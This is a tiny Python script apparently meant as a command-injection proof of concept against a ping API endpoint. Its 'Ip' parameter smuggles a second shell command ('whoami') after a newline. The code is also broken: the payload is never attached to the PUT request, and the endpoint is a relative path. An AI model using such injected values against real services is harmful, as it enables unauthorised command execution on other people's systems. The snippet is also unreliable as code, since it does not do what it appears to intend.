import urllib.request
endpoint = "/api/v1/scenario/1"
payload = {"type": "ping", "parameter": {"Ip": "127.0.0.1\nwhoami"}}
request = urllib.request.Request(endpoint, data=b"", method="PUT")
urllib.request.urlopen(request)
